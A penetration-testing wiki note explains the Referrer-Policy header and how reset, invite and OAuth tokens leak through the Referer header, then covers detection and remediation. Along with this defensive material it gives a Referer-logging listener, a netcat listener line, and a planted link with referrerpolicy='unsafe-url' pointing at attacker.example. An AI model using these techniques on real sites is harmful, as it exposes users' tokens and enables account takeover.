# Referrer-Policy

`Referrer-Policy` decides how much of the current URL the browser attaches to outbound requests and navigations in the `Referer` header — which turns a URL-design mistake into a token disclosure whenever the policy is permissive and the URL contains a secret.

> [!warning] Authorized use only
> Demonstrating referrer leakage means capturing a real URL — often one containing a live reset token, invite code or authorization code — on a listener you control. Do it only against applications in a signed engagement scope, using test accounts issued to you, and destroy the captured values afterwards. Never point a leak listener at a production account belonging to a real user.

---

## Overview

Two separate things are in play and conflating them produces bad findings:

- **`Referer`** (the misspelling is in the protocol, and permanent) is a *request* header the browser adds when a document causes a request to another URL. Its content is decided by the referrer policy in force.
- **`Referrer-Policy`** is the *response* header — a **W3C WebAppSec** specification, [Referrer Policy](https://www.w3.org/TR/referrer-policy/) — by which a document declares how much of its own URL may be disclosed.

The header is not the vulnerability. The vulnerability is a secret in a URL. `Referrer-Policy` only decides how many third parties receive a copy of it. That distinction matters when you write the report: the remediation is "stop putting tokens in query strings", and tightening the policy is the compensating control.

**The default is now protective.** Per MDN, `strict-origin-when-cross-origin` "is the default policy if no policy is specified, or if the provided value is invalid (see spec revision November 2020). Previously the default was `no-referrer-when-downgrade`." A modern browser hitting a page with *no* `Referrer-Policy` header therefore sends only the origin cross-origin. This inverts the classic finding: an **absent** header is usually fine, and an **explicitly permissive** header is the bug. Scanners that report "Referrer-Policy missing" as a vulnerability are grading the wrong thing.

---

## How It Works

### The policy values

Definitions below are quoted from [MDN — Referrer-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Referrer-Policy).

| Value | What is sent | Leaks path + query cross-origin? |
| --- | --- | --- |
| `no-referrer` | "The `Referer` header will be omitted: sent requests do not include any referrer information." | No — nothing at all |
| `origin` | "Send only the origin in the `Referer` header. For example, a document at `https://example.com/page.html` will send the referrer `https://example.com/`." | No |
| `same-origin` | "Send the origin, path, and query string for same-origin requests. Don't send the `Referer` header for cross-origin requests." | No |
| `strict-origin` | "Send only the origin when the protocol security level stays the same (HTTPS→HTTPS). Don't send the `Referer` header to less secure destinations (HTTPS→HTTP)." | No |
| `strict-origin-when-cross-origin` **(default)** | "Send the origin, path, and query string when performing a same-origin request. For cross-origin requests send the origin (only) when the protocol security level stays same (HTTPS→HTTPS). Don't send the `Referer` header to less secure destinations (HTTPS→HTTP)." | No |
| `origin-when-cross-origin` | "When performing a same-origin request, send the origin, path, and query string. Send only the origin for cross origin requests and requests to less secure destinations (HTTPS→HTTP)." | No, but leaks the origin on a downgrade |
| `no-referrer-when-downgrade` | "Send the origin, path, and query string in `Referer` when the protocol security level stays the same or improves (HTTP→HTTP, HTTP→HTTPS, HTTPS→HTTPS). Don't send the `Referer` header for requests to less secure destinations (HTTPS→HTTP)." | **Yes** — the old web default |
| `unsafe-url` | "Send the origin, path, and query string when performing any request, regardless of security." | **Yes, always** |

Only the last two rows are findings on their own. Everything above them keeps the path and query inside the origin.

### Where a policy can come from

MDN documents four mechanisms, and they do not all have the same reach:

```http
Referrer-Policy: strict-origin-when-cross-origin
```

```html
<!-- document-wide, must be written WITH the dash -->
<meta name="referrer" content="no-referrer" />

<!-- per element: a, area, img, iframe, script, link -->
<a href="https://partner.example/" referrerpolicy="origin">partner</a>
<img src="https://cdn.example/px.gif" referrerpolicy="no-referrer">

<!-- link relation: written WITHOUT the dash -->
<a href="https://external.example/" rel="noreferrer">external</a>
```

Two traps live here. The first is the dash: `rel="noreferrer"` has no dash, `<meta name="referrer" content="no-referrer">` does. The second is precedence — an element-level `referrerpolicy` overrides the document policy for that request, so a strict header on the response can be undone by one attribute in an injected or partner-supplied tag.

### Fallback lists

MDN: *"If you want to specify a fallback policy for browsers with limited support, use a comma-separated list with the desired policy specified last."* GitHub does exactly this in production:

```bash
curl -sS -D - -o /dev/null https://github.com/ | tr -d '\r' | grep -i '^referrer-policy'
```

```text
referrer-policy: origin-when-cross-origin, strict-origin-when-cross-origin
```

The browser takes the **last value it understands**, so a current engine applies `strict-origin-when-cross-origin` and an ancient one falls back to `origin-when-cross-origin`. Read a comma-separated value from right to left, and note that MDN adds: "Specifying multiple values is only supported in the `Referrer-Policy` HTTP header, and **not** in the `referrerpolicy` attribute."

### What `Referer` never contains

The fragment is not part of the referrer, and neither is `username:password` in the URL. That is why the OAuth implicit flow places tokens after `#` — a specification-level defence that has historically been broken by browser bugs, which is covered in [[OAuth-Token-Leakage]] rather than here.

---

## Finding It

### Read the header, then read it correctly

```bash
curl -sS -L -D - -o /dev/null https://target.example/ | tr -d '\r' | grep -i '^referrer-policy'
```

Three outcomes, and only one is a finding:

| Observed | Verdict |
| --- | --- |
| No header at all | Browser default `strict-origin-when-cross-origin` applies — not a finding by itself |
| `strict-origin-when-cross-origin`, `same-origin`, `strict-origin`, `no-referrer`, `origin` | Effective |
| `unsafe-url`, `no-referrer-when-downgrade`, or a list ending in one of them | **Finding** — pair it with a URL that carries a secret |

### Find the secrets in URLs — that is the actual bug

The header is only exploitable when the URL is worth stealing. Hunt for the pattern first:

```bash
# Sensitive-looking parameters across a crawl / proxy export
grep -hoiE '[?&](token|reset|invite|key|api_key|apikey|auth|sso|code|state|session|sig|signature|otp|activation|confirm)=[^&"'"'"' ]+' urls.txt \
  | sort -u | head -50
```

Then confirm the page carrying that URL loads anything cross-origin. A secret in a URL leaks only if the page makes an outbound request or offers an outbound link:

```bash
CB='https://target.example/account/reset?token=REDACTED'
curl -sS "$CB" \
  | grep -oiE '<(script|img|iframe|link|source|video)[^>]+(src|href)="https?://[^"]+"' \
  | sort -u
```

Any host in that list that is not the target's own origin receives the full URL under a permissive policy — the third party's access log becomes the disclosure channel, and you have no control over who reads it.

### Observe the header, do not reason about it

Behaviour is versioned and per-element. Stand up a listener and watch what actually arrives.

```python
# reflog.py — origin B: log the Referer of every inbound request
import http.server, socketserver

class B(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def do_GET(self):
        print("Referer: %s" % self.headers.get("Referer", "<none>"), flush=True)
        self.send_response(404); self.send_header("Content-Length", "0"); self.end_headers()
    def log_message(self, *a):
        pass

socketserver.TCPServer(("127.0.0.1", 8192), B).serve_forever()
```

Origin A serves a page at a URL containing a fake token, embeds an image from origin B, and applies whatever policy is under test. Loading `http://127.0.0.1:8193/secret/reset?token=A1B2C3D4` under four policies in Chrome 151 produced this, verbatim from the listener:

```text
default                            Referer: http://127.0.0.1:8193/
unsafe-url                         Referer: http://127.0.0.1:8193/secret/reset?token=A1B2C3D4&policy=unsafe-url
no-referrer                        Referer: <none>
same-origin                        Referer: <none>
no-referrer-when-downgrade         Referer: http://127.0.0.1:8193/secret/reset?token=A1B2C3D4&policy=no-referrer-when-downgrade
```

The default sends the origin and nothing else. `unsafe-url` and `no-referrer-when-downgrade` hand the token to a third party in full. That five-line capture is the entire finding, and it is far more persuasive in a report than the header value on its own.

A quicker version with no lab: `nc -lvnp 8081` as the listener, and an `<img src="http://YOUR-IP:8081/x.png">` injected into a page you are already testing, or a link you click from the sensitive page.

### Check the client-side view

```javascript
// From the DevTools console on the sensitive page — what does the page itself think?
document.referrer                                 // what THIS page received
// and, to see what it will send onward, watch the Network tab's request headers
```

`document.referrer` is governed by the same policy, so a page that reads it for security decisions (a weak referer-based access control) inherits every one of these behaviours. That interaction is developed in [[Referer-based-access-control]].

---

## Exploitation

### Pattern 1 — token in the URL, third-party asset on the page

The archetype. A password-reset link is emailed as `https://target.example/reset?token=…`. The reset page loads an analytics tag, a font, a chat widget or a CDN-hosted script. Under `unsafe-url` (or the legacy `no-referrer-when-downgrade` over HTTPS→HTTPS), every one of those hosts receives:

```http
GET /tag.js HTTP/1.1
Host: cdn.analytics.example
Referer: https://target.example/reset?token=8f3a91c2d4e5b6a7
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: no-cors
Sec-Fetch-Dest: script
```

Whoever reads that host's logs — its operator, a compromised account there, or an attacker who takes over the hostname — can complete the reset. The exploit requires no interaction with the victim beyond opening their own email link. Chain it into [[Password-Reset]] and [[Password-Reset-Poisoning]] for the full account-takeover write-up.

### Pattern 2 — outbound link from a sensitive page

If the sensitive page offers any link the attacker can reach — a user-supplied profile URL, a "share" link, a comment containing a URL, an advert slot — clicking it discloses the current URL. An attacker who can plant one link on the reset or invite page turns a passive leak into a targeted one:

```html
<!-- Planted in user-controlled content on the sensitive page. -->
<a href="https://attacker.example/continue" referrerpolicy="unsafe-url">Continue &rarr;</a>
```

The element-level attribute **overrides a strict document policy**, so this works even where the response header is correct. Anywhere your application renders attacker-influenced HTML, `referrerpolicy` belongs in the same sanitiser allowlist decision as `href` — see [[HTML-Injection-Vulnerability]].

### Pattern 3 — OAuth and SSO

The authorization response places `code` and `state` in the query string of the callback URL. If the callback page loads third-party resources and the policy is permissive, both leak. This is treated as a first-class attack by IETF **RFC 9700** (*Best Current Practice for OAuth 2.0 Security*, BCP 240, January 2025) — §4.2 *Credential Leakage via Referer Headers* — whose countermeasure is to "Suppress the `Referer` header by applying an appropriate Referrer Policy … (either as part of the `referrer` meta attribute or by setting a `Referrer-Policy` header)", with `no-referrer` given as the complete-suppression example. The full development of that attack, including the symmetric leak from the authorization server's own consent page, is in [[OAuth-Token-Leakage]]. IETF **RFC 6819** §4.4.1.1 flagged the same channel a decade earlier: *"Browsers frequently pass a 'referer' header when a web page embeds content, or when a user travels from one web page to another web page. These referrer headers may be sent even when the origin site does not trust the destination site. The referrer header is commonly logged for traffic analysis purposes."*

### Pattern 4 — internal path and identifier disclosure

Even where nothing in the URL is a credential, `unsafe-url` leaks structure to every third party the page touches: internal hostnames on an intranet portal, customer identifiers in a path segment, ticket numbers, document IDs, and the existence of `/admin/…` routes. That is reconnaissance handed to an outside party for free, and on a regulated system it may itself be a personal-data disclosure — see [[Personally-Identifiable-Information-(PII)]].

### Why an application ships `unsafe-url` deliberately

Do not assume incompetence, because that shapes the remediation conversation. Affiliate attribution, ad-network conversion tracking, and some legacy CSRF checks read the full referrer. The right answer is almost never "delete the policy": it is per-element `referrerpolicy` on the specific outbound links that need attribution, with a strict document-level default behind it.

---

## Impact

| Scenario | What the attacker gains | Typical severity |
| --- | --- | --- |
| `unsafe-url` on a password-reset page carrying the reset token | Account takeover for every user who opens the link | High |
| `unsafe-url` on an OAuth callback carrying `code` and `state` | Authorization-code injection, account linking abuse | High |
| Permissive policy + session identifier in the query string | Session hijacking — see [[Types-of-Session-Hijacking]] | High |
| Permissive policy + invite / activation token in URL | Unauthorised account creation or privilege grant | Medium to high |
| Element-level `referrerpolicy="unsafe-url"` reachable via stored HTML injection | Targeted disclosure of whatever page the injection sits on | Medium |
| `no-referrer-when-downgrade` on an all-HTTPS site with tokens in URLs | Same as `unsafe-url` in practice, because no downgrade ever occurs | Medium |
| Permissive policy, no secrets anywhere in URLs | Internal path and identifier disclosure to third parties | Low |
| Header absent, browser default applies, no secrets in URLs | None | Informational |

Severity is driven by **what is in the URL**, not by the header value. Two applications with the identical `Referrer-Policy: unsafe-url` can warrant a High and an Informational.

---

## Detection

- **Grep your own logs for other people's URLs.** The mirror image of the attack: if your access logs contain `Referer` values carrying third-party tokens, *you* are the third party receiving someone else's leak. Alert on `Referer` values matching credential-shaped parameters and quarantine them — retaining them is a liability.
- **Log-hygiene rule for `Referer`.** Strip or hash the query string of the `Referer` field before it reaches long-term log storage, an analytics warehouse, or an error-reporting service. Most leak-to-a-third-party incidents are ultimately log-retention incidents.
- **CI assertion on the header value, not its presence.** Fail the build on `unsafe-url` and on `no-referrer-when-downgrade` anywhere in the response set. Because the browser default is already safe, "header absent" should *not* fail the build — that rule generates noise and trains people to ignore it.
- **Assert on the URL shape instead.** A far higher-signal check: fail the pipeline if any route emits a URL containing a parameter named like a credential. That catches the real defect before the header ever matters.
- **Scan templates for the override.** `grep -rn 'referrerpolicy' templates/` and `grep -rn 'name="referrer"' templates/`. A single element-level attribute defeats a correct response header, and it will not appear in any header scan.
- **Watch third-party tags.** A tag manager that lets marketing add arbitrary vendors is a mechanism for adding new recipients of your referrers without an engineering change. Inventory the outbound hosts on sensitive pages and treat the list as a controlled asset; [[Content-Security-Policy]] `connect-src`/`script-src` reporting gives you that inventory for free.

---

## Remediation

1. **Take the secret out of the URL.** Reset, invite, activation and confirmation tokens belong in a `POST` body or an opaque one-time exchange, not a query string. This is the fix; everything below is defence in depth. RFC 9700 §4.3.2 states the same rule for OAuth: "Clients MUST NOT pass access tokens in a URI query parameter."
2. **Set a strict document-level default.** `strict-origin-when-cross-origin` matches the browser default and is the safe baseline. Use `same-origin` or `no-referrer` on pages that carry sensitive URLs and have no attribution requirement.

```apache
Header always set Referrer-Policy "strict-origin-when-cross-origin"
<LocationMatch "^/(reset|invite|oauth/callback)">
    Header always set Referrer-Policy "no-referrer"
</LocationMatch>
```

```nginx
add_header Referrer-Policy "strict-origin-when-cross-origin" always;

location ~ ^/(reset|invite|oauth/callback) {
    # Any add_header here discards the ones inherited from the server block,
    # so every header this route needs must be repeated inside it.
    add_header Referrer-Policy "no-referrer" always;
    add_header X-Content-Type-Options "nosniff" always;
    add_header Cache-Control "no-store" always;
}
```

```php
<?php
// Strict by default; tighten further on pages whose URL carries a token.
$sensitive = ['/reset', '/invite', '/oauth/callback'];
$path      = parse_url($_SERVER['REQUEST_URI'] ?? '/', PHP_URL_PATH);

header('Referrer-Policy: ' .
    (in_array($path, $sensitive, true) ? 'no-referrer' : 'strict-origin-when-cross-origin'));
```

3. **Do not use `unsafe-url` document-wide for attribution.** Apply `referrerpolicy` to the specific outbound links that need it and leave the document strict.
4. **Add `rel="noopener noreferrer"` to user-supplied outbound links.** `noreferrer` suppresses the header and `noopener` severs `window.opener`, closing tab-nabbing in the same attribute — see [[Open-Redirect-Exploitation]] and [[Cross-Origin-Isolation-Headers]].
5. **Treat `referrerpolicy` as a dangerous attribute in HTML sanitisation.** If your sanitiser allows `<a href>`, decide explicitly whether it allows `referrerpolicy`; the default answer should be no.
6. **Do not build access control on `Referer`.** It is attacker-influenced, absent under strict policies, and stripped by privacy tooling. See [[Referer-based-access-control]].
7. **Set the policy centrally**, at the edge or in one middleware, so error pages and API routes are covered — the same coverage problem as every other header in this sub-module.

---

## References

- [W3C — Referrer Policy](https://www.w3.org/TR/referrer-policy/)
- [MDN — Referrer-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Referrer-Policy)
- [MDN — Referer](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Referer)
- [IETF RFC 9700 — Best Current Practice for OAuth 2.0 Security (BCP 240, January 2025)](https://datatracker.ietf.org/doc/rfc9700/) — §4.2 credential leakage via `Referer`, §4.3.2 no tokens in query parameters
- [IETF RFC 6819 — OAuth 2.0 Threat Model and Security Considerations](https://datatracker.ietf.org/doc/html/rfc6819) — §4.4.1.1 on referrer headers
- [OWASP Cheat Sheet Series — HTTP Headers](https://cheatsheetseries.owasp.org/cheatsheets/HTTP_Headers_Cheat_Sheet.html)

---

## Related

- [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]] — the sub-module hub that indexes every header note.
- [[OAuth-Token-Leakage]] — the full development of `code` and token disclosure through `Referer`, history and `window.opener`.
- [[Password-Reset]] — where reset tokens end up in URLs in the first place.
- [[Password-Reset-Poisoning]] — the companion attack on the same reset flow.
- [[Referer-based-access-control]] — why the header on the *request* side is not an authorisation input.
- [[Personally-Identifiable-Information-(PII)]] — identifiers in URLs as a disclosure in their own right.
- [[Types-of-Session-Hijacking]] — the outcome when the leaked parameter is a session identifier.
- [[Open-Redirect-Exploitation]] — the other way a sensitive URL escapes the origin.
- [[Analyse-HTTP-Response-Security-Headers]] — enumerating this header across routes and hosts.
- [[Fetch-Metadata-Headers]] — request-side metadata that survives referrer suppression and is not attacker-controllable.
